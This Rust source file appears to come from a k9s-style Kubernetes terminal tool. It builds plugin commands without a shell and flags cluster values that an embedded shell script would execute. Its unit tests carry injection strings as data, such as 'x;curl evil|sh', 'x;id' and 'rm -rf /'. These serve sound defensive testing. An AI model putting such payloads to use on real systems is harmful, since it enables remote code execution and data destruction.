//! Turning a plugin into an argv-level [`CommandSpec`]. No shell is ever involved:
//! `command` is the program, `args` are expanded one by one, and `pipes` are
//! split with shell-word rules but never expanded (as in k9s).

use crate::set::PluginEntry;
use crate::vars::Vars;

/// A process to start, as argv. Nothing here is interpreted by a shell.
///
/// The bools mirror the flags of the k9s plugin model one-to-one.
#[expect(
    clippy::struct_excessive_bools,
    reason = "the bools mirror the flags of the k9s plugin model one-to-one"
)]
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct CommandSpec {
    /// Executable, exactly as written in `command:`.
    pub program: String,
    /// Arguments, each one already expanded.
    pub args: Vec<String>,
    /// Extra environment for the child. k9s adds none, so this is empty.
    pub env: Vec<(String, String)>,
    /// Run without suspending the TUI.
    pub background: bool,
    /// Replace the screen with the output when it finishes.
    pub overwrite_output: bool,
    /// Later stages; each stage's stdout feeds the next stage's stdin.
    pub pipes: Vec<CommandSpec>,
    /// The user must confirm before this runs.
    pub needs_confirm: bool,
    /// The plugin is marked dangerous.
    pub dangerous: bool,
}

impl CommandSpec {
    /// A pipe stage: program and arguments only.
    pub fn stage(program: String, args: Vec<String>) -> Self {
        Self {
            program,
            args,
            ..Self::default()
        }
    }
}

/// Why a `pipes:` entry was rejected.
#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
#[non_exhaustive]
pub enum PipeError {
    /// Quotes or escapes do not balance.
    #[error("malformed pipe {0:?}")]
    Malformed(String),
    /// The pipe has no program or no arguments; k9s silently skips these.
    #[error("pipe {0:?} needs a program and at least one argument")]
    TooShort(String),
}

/// Split a pipe string into words using POSIX-shell quoting rules,
/// without any expansion.
///
/// # Errors
///
/// Returns `None` when a quote or trailing backslash is unterminated.
pub fn split_words(src: &str) -> Option<Vec<String>> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut in_word = false;
    let mut chars = src.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\'' => {
                in_word = true;
                loop {
                    match chars.next()? {
                        '\'' => break,
                        ch => cur.push(ch),
                    }
                }
            }
            '"' => {
                in_word = true;
                loop {
                    match chars.next()? {
                        '"' => break,
                        '\\' => match chars.peek().copied() {
                            Some(n @ ('"' | '\\' | '$' | '`')) => {
                                cur.push(n);
                                chars.next();
                            }
                            _ => cur.push('\\'),
                        },
                        ch => cur.push(ch),
                    }
                }
            }
            '\\' => {
                in_word = true;
                cur.push(chars.next()?);
            }
            c if c.is_whitespace() => {
                if in_word {
                    out.push(std::mem::take(&mut cur));
                    in_word = false;
                }
            }
            c => {
                in_word = true;
                cur.push(c);
            }
        }
    }
    if in_word {
        out.push(cur);
    }
    Some(out)
}

/// Parse one `pipes:` entry into an unexpanded stage.
///
/// # Errors
///
/// See [`PipeError`].
pub fn parse_pipe(src: &str) -> Result<CommandSpec, PipeError> {
    let mut words = split_words(src).ok_or_else(|| PipeError::Malformed(src.to_owned()))?;
    if words.len() < 2 {
        return Err(PipeError::TooShort(src.to_owned()));
    }
    let program = words.remove(0);
    Ok(CommandSpec::stage(program, words))
}

/// Build the process for `entry` with `vars` already holding the selection and inputs.
pub fn build_command(entry: &PluginEntry, vars: &Vars) -> CommandSpec {
    let plugin = &entry.plugin;
    CommandSpec {
        program: plugin.command.clone(),
        args: plugin.args.iter().map(|a| vars.expand(&a.0)).collect(),
        env: Vec::new(),
        background: plugin.background,
        overwrite_output: plugin.overwrite_output,
        pipes: entry.pipes.clone(),
        needs_confirm: plugin.should_confirm(),
        dangerous: plugin.dangerous,
    }
}

/// The family of a program that runs its arguments as a script.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Interp {
    /// `sh` and its relatives, `fish` and the C shells: a script with `-c`
    /// (`fish` also with `-C` and `--init-command`).
    Posix,
    /// Windows PowerShell and `pwsh`, which run positional arguments too.
    PowerShell,
    /// The Windows command prompt: a script with `/c` or `/k`.
    Cmd,
}

/// The file name of `program`, lower-cased, without `.exe`.
fn program_name(program: &str) -> String {
    let base = program
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or_default()
        .to_ascii_lowercase();
    base.strip_suffix(".exe").unwrap_or(&base).to_owned()
}

/// Which interpreter `program` names, if any. The directory (`/` or `\\`), the
/// case and a trailing `.exe` do not matter.
#[must_use]
pub fn interpreter(program: &str) -> Option<Interp> {
    match program_name(program).as_str() {
        "sh" | "bash" | "zsh" | "dash" | "ash" | "ksh" | "mksh" | "yash" | "fish" | "csh"
        | "tcsh" => Some(Interp::Posix),
        "pwsh" | "powershell" => Some(Interp::PowerShell),
        "cmd" => Some(Interp::Cmd),
        _ => None,
    }
}

/// The interpreters `entry` hands a script to. Every word of the command line is
/// looked at, so wrappers (`env bash -c`, `kubectl exec … -- pwsh -c`) count.
fn script_interpreters(entry: &PluginEntry) -> impl Iterator<Item = Interp> {
    let words: Vec<&str> = std::iter::once(entry.plugin.command.as_str())
        .chain(entry.plugin.args.iter().map(|a| a.0.as_str()))
        .collect();
    let dash_c = |w: &str| {
        (w.starts_with('-') && !w.starts_with("--") && w.contains('c'))
            || w == "--command"
            || w.starts_with("--command=")
    };
    // `fish` runs a script before anything else with `-C` as well. Other
    // shells read `-C` as `noclobber`.
    let init_command = |w: &str| {
        (w.starts_with('-') && !w.starts_with("--") && w.contains('C'))
            || w == "--init-command"
            || w.starts_with("--init-command=")
    };
    // `cmd` also takes the script glued to the switch (`/cecho`, `/kdir`).
    let slash_c = |w: &str| {
        w.get(..2)
            .is_some_and(|s| s.eq_ignore_ascii_case("/c") || s.eq_ignore_ascii_case("/k"))
    };
    (0..words.len()).filter_map(move |i| {
        let kind = interpreter(words[i])?;
        let rest = &words[i + 1..];
        let script = match kind {
            Interp::Posix => {
                let fish = program_name(words[i]) == "fish";
                rest.iter().any(|w| dash_c(w) || (fish && init_command(w)))
            }
            Interp::PowerShell => true,
            Interp::Cmd => rest.iter().any(|w| slash_c(w)),
        };
        script.then_some(kind)
    })
}

/// Does `entry` hand a script to an [`Interp`]: `bash -c …`, `cmd /c …`,
/// PowerShell with or without flags, also among the arguments
/// (`kubectl exec … -- sh -c …`)?
#[must_use]
pub fn runs_shell_script(entry: &PluginEntry) -> bool {
    script_interpreters(entry).next().is_some()
}

/// Characters a shell takes literally wherever they are pasted. Object names
/// and namespaces consist of these. PowerShell and `cmd` also read `%`.
fn shell_safe(value: &str, windows: bool) -> bool {
    value
        .chars()
        .all(|c| c.is_alphanumeric() || "._-:/@=+,".contains(c) || (c == '%' && !windows))
}

/// Values from the cluster (or the filter) that a shell script of `entry`
/// would run rather than read, as `(variable, value)`. k9s pastes them in
/// unquoted and so does k9rs, to keep k9s plugins working; quoting cannot be
/// added safely without knowing where in the script a reference stands. The
/// caller asks the user instead.
#[must_use]
pub fn unsafe_shell_values(entry: &PluginEntry, vars: &Vars) -> Vec<(String, String)> {
    let kinds: Vec<Interp> = script_interpreters(entry).collect();
    if kinds.is_empty() {
        return Vec::new();
    }
    let windows = kinds.iter().any(|k| *k != Interp::Posix);
    let from_cluster = |name: &str| {
        matches!(name, "NAME" | "NAMESPACE" | "POD" | "FILTER") || name.starts_with("COL-")
    };
    let mut found: Vec<(String, String)> = entry
        .plugin
        .args
        .iter()
        .flat_map(|a| vars.references(&a.0))
        .filter(|(name, value)| from_cluster(name) && !shell_safe(value, windows))
        .collect();
    found.sort();
    found.dedup();
    found
}

#[cfg(test)]
mod tests {
    use super::*;

    fn entry(yaml: &str) -> PluginEntry {
        let plugins = k9rs_config::parse_str::<k9rs_config::k9s::Plugins>("test", yaml)
            .unwrap()
            .value;
        let (set, _) = crate::PluginSet::from_config(&plugins, &[]);
        set.entries()[0].clone()
    }

    /// SEC-4.
    #[test]
    fn cluster_values_with_shell_syntax_are_reported_for_shell_scripts_only() {
        let mut vars = Vars::new();
        vars.set("NAME", "web-1");
        vars.set("COL-IMAGE", "x;curl evil|sh");
        vars.set("CONTEXT", "my context");
        let script = "args: [-c, 'echo $NAME ${col-image} $CONTEXT']";
        let p = |command: &str, args: &str| {
            entry(&format!(
                "plugins: {{p: {{shortCut: Ctrl-T, scopes: [all], command: {command}, {args}}}}}"
            ))
        };
        let bad = vec![("COL-IMAGE".to_owned(), "x;curl evil|sh".to_owned())];
        assert_eq!(unsafe_shell_values(&p("bash", script), &vars), bad);
        let nested = "args: [exec, p, --, /bin/sh, -c, 'echo $COL-IMAGE']";
        assert_eq!(unsafe_shell_values(&p("kubectl", nested), &vars), bad);
        // Without a shell the value is one argument, whatever it holds.
        let risky = unsafe_shell_values(&p("echo", "args: ['$COL-IMAGE']"), &vars);
        assert!(risky.is_empty(), "{risky:?}");
    }

    /// A plugin running `words`, the first of which is the command.
    fn plugin(words: &[&str]) -> PluginEntry {
        let quoted: Vec<String> = words.iter().map(|w| format!("'{w}'")).collect();
        entry(&format!(
            "plugins: {{p: {{shortCut: Ctrl-T, scopes: [all], command: {}, args: [{}]}}}}",
            quoted[0],
            quoted[1..].join(", ")
        ))
    }

    #[test]
    fn interpreter_names_ignore_directory_case_and_exe() {
        for (word, kind) in [
            ("sh", Interp::Posix),
            ("/usr/local/bin/yash", Interp::Posix),
            ("ZSH.EXE", Interp::Posix),
            ("PowerShell.exe", Interp::PowerShell),
            (
                r"C:\Program Files\PowerShell\7\pwsh.exe",
                Interp::PowerShell,
            ),
            (r"C:\Windows\System32\cmd.exe", Interp::Cmd),
        ] {
            assert_eq!(interpreter(word), Some(kind), "{word}");
        }
        for word in ["", "dive", "ssh", "bash.sh", "cmdline", "/bin/sh/"] {
            assert_eq!(interpreter(word), None, "{word}");
        }
    }

    #[test]
    fn every_interpreter_script_is_checked() {
        let mut vars = Vars::new();
        vars.set("COL-IMAGE", "x;id");
        let bad = vec![("COL-IMAGE".to_owned(), "x;id".to_owned())];
        let scripts: &[&[&str]] = &[
            &["pwsh", "-c", "echo $COL-IMAGE"],
            &["powershell", "echo", "$COL-IMAGE"],
            &["cmd", "/c", "echo $COL-IMAGE"],
            &["CMD", "/C", "echo $COL-IMAGE"],
            &["cmd", "/k", "echo $COL-IMAGE"],
            &["/usr/bin/bash.exe", "-c", "echo $COL-IMAGE"],
            &[r"C:\Windows\System32\bash.exe", "-c", "echo $COL-IMAGE"],
            &["BASH", "-c", "echo $COL-IMAGE"],
            &["tcsh", "-c", "echo $COL-IMAGE"],
            &["mksh", "-c", "echo $COL-IMAGE"],
            &["fish", "--command", "echo $COL-IMAGE"],
            &["fish", "--command=echo $COL-IMAGE"],
            &["fish", "-C", "echo $COL-IMAGE"],
            &["/usr/bin/fish", "--init-command", "echo $COL-IMAGE"],
            &["fish.exe", "--init-command=echo $COL-IMAGE"],
            &["cmd", "/cecho $COL-IMAGE"],
            &["cmd.exe", "/Kecho $COL-IMAGE"],
            &[
                "kubectl",
                "exec",
                "p",
                "--",
                "pwsh",
                "-c",
                "echo $COL-IMAGE",
            ],
            &["env", "bash", "-c", "echo $COL-IMAGE"],
        ];
        for words in scripts {
            assert_eq!(unsafe_shell_values(&plugin(words), &vars), bad, "{words:?}");
        }
        let others: &[&[&str]] = &[
            &["dive", "$COL-IMAGE"],
            &["kubectl", "describe", "pod", "$COL-IMAGE"],
            &["bash", "script.sh", "$COL-IMAGE"],
            &["cmd", "$COL-IMAGE"],
            &["cmd", "/q", "$COL-IMAGE"],
            &["bash", "-C", "script.sh", "$COL-IMAGE"],
            &["bash", "--init-command", "$COL-IMAGE"],
        ];
        for words in others {
            assert!(!runs_shell_script(&plugin(words)), "{words:?}");
            assert_eq!(unsafe_shell_values(&plugin(words), &vars), [], "{words:?}");
        }
    }

    #[test]
    fn powershell_and_cmd_refuse_more_characters() {
        let asked = |words: &[&str], value: &str| {
            let mut vars = Vars::new();
            vars.set("NAME", value);
            !unsafe_shell_values(&plugin(words), &vars).is_empty()
        };
        let ps: &[&str] = &["pwsh", "-c", "echo $NAME"];
        let cmd: &[&str] = &["cmd", "/c", "echo $NAME"];
        let sh: &[&str] = &["sh", "-c", "echo $NAME"];
        for c in "`$()&%^|;<>'\"".chars() {
            let value = format!("a{c}b");
            assert!(asked(ps, &value), "{value}");
            assert!(asked(cmd, &value), "{value}");
        }
        for words in [ps, cmd, sh] {
            assert!(!asked(words, "web-1"), "{words:?}");
        }
        assert!(!asked(sh, "50%"));
    }

    #[test]
    fn splits_like_shell_words_without_expanding() {
        assert_eq!(
            split_words("grep -v 'a b' \"c \\\"d\" $HOME").unwrap(),
            vec!["grep", "-v", "a b", "c \"d", "$HOME"]
        );
        // Only whitespace separates words; shell operators are plain arguments.
        assert_eq!(
            split_words("jq . ; rm -rf / | `id` $(whoami)").unwrap(),
            vec!["jq", ".", ";", "rm", "-rf", "/", "|", "`id`", "$(whoami)"]
        );
        assert_eq!(split_words("a\\ b").unwrap(), vec!["a b"]);
        assert_eq!(split_words("''").unwrap(), vec![""]);
        assert!(split_words("echo 'open").is_none());
        assert!(split_words("echo \\").is_none());
        assert_eq!(split_words("   ").unwrap(), Vec::<String>::new());
    }

    #[test]
    fn pipes_need_a_program_and_an_argument() {
        let p = parse_pipe("jq -r '.items[]'").unwrap();
        assert_eq!(p.program, "jq");
        assert_eq!(p.args, vec!["-r", ".items[]"]);
        assert!(p.pipes.is_empty(), "{:?}", p.pipes);
        assert!(matches!(parse_pipe("less"), Err(PipeError::TooShort(_))));
        assert!(matches!(parse_pipe("jq 'x"), Err(PipeError::Malformed(_))));
    }
}
